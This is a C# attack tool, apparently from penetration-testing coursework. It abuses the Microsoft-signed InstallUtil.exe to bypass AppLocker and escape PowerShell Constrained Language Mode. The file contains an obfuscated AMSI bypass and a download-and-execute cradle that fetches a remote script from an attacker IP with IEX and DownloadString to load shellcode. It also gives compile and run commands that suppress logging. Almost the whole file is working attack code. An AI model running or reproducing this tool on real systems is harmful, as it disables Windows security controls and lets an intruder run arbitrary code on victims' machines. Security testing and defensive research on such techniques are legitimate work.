/*
╔══════════════════════════════════════════════════════════════════════════════╗
║     CLM BYPASS — InstallUtil Version (AppLocker Bypass)                      ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Use when AppLocker blocks .exe but allows InstallUtil.exe                   ║
║                                                                              ║
║  COMPILE:                                                                    ║
║    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^                 ║
║      /target:library /platform:x64 ^                                         ║
║      /reference:C:\Windows\assembly\GAC_MSIL\                                ║
║        System.Management.Automation\1.0.0.0__31bf3856ad364e35\               ║
║        System.Management.Automation.dll ^                                    ║
║      /reference:System.Configuration.Install.dll ^                           ║
║      /out:clm_bypass.dll ^                                                   ║
║      clm_bypass_installutil.cs                                               ║
║                                                                              ║
║  EXECUTE:                                                                    ║
║    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe ^          ║
║      /logfile= /LogToConsole=false /U clm_bypass.dll                         ║
║                                                                              ║
║  WHY THIS WORKS:                                                             ║
║    - InstallUtil.exe is Microsoft-signed → AppLocker allows it               ║
║    - The /U flag calls Uninstall() → that's where our payload lives          ║
║    - /logfile= /LogToConsole=false = suppress all output                    ║
║    - Our Uninstall() creates a FullLanguage runspace → bypasses CLM          ║
╚══════════════════════════════════════════════════════════════════════════════╝
*/

using System;
using System.Net;
using System.Collections;
using System.Configuration.Install;
using System.Management.Automation;
using System.Management.Automation.Runspaces;

[System.ComponentModel.RunInstaller(true)]
public class Bypass : Installer
{
    // ============================================================
    // CHANGE THIS to your Kali IP
    // ============================================================
    private static string CRADLE_URL = "http://192.168.45.175/ps_runner_cradle.ps1";
    
    // AMSI bypass script (runs inside our runspace before payload)
    private static string AMSI_BYPASS = @"
$t=[Ref].Assembly.GetTypes()|%{if($_.Name -like '*iUtils'){$_}}
$f=$t.GetFields('NonPublic,Static')|?{$_.Name -like '*Context'}
$f.SetValue($null,[IntPtr]::Zero)
";

    // ============================================================
    // Uninstall() — Called by InstallUtil when /U flag is used
    // ============================================================
    public override void Uninstall(IDictionary savedState)
    {
        // Create a FullLanguage runspace (bypasses CLM)
        Runspace rs = RunspaceFactory.CreateRunspace();
        rs.Open();
        
        // Step 1: Bypass AMSI inside our runspace
        PowerShell amsiPS = PowerShell.Create();
        amsiPS.Runspace = rs;
        amsiPS.AddScript(AMSI_BYPASS);
        amsiPS.Invoke();
        amsiPS.Dispose();
        
        // Step 2: Download and execute our cradle
        // The cradle handles: AES decryption → VirtualAlloc → CreateThread
        PowerShell payloadPS = PowerShell.Create();
        payloadPS.Runspace = rs;
        payloadPS.AddScript(
            "IEX(New-Object Net.WebClient).DownloadString('" + CRADLE_URL + "')"
        );
        payloadPS.Invoke();
        payloadPS.Dispose();
        
        rs.Close();
    }
}
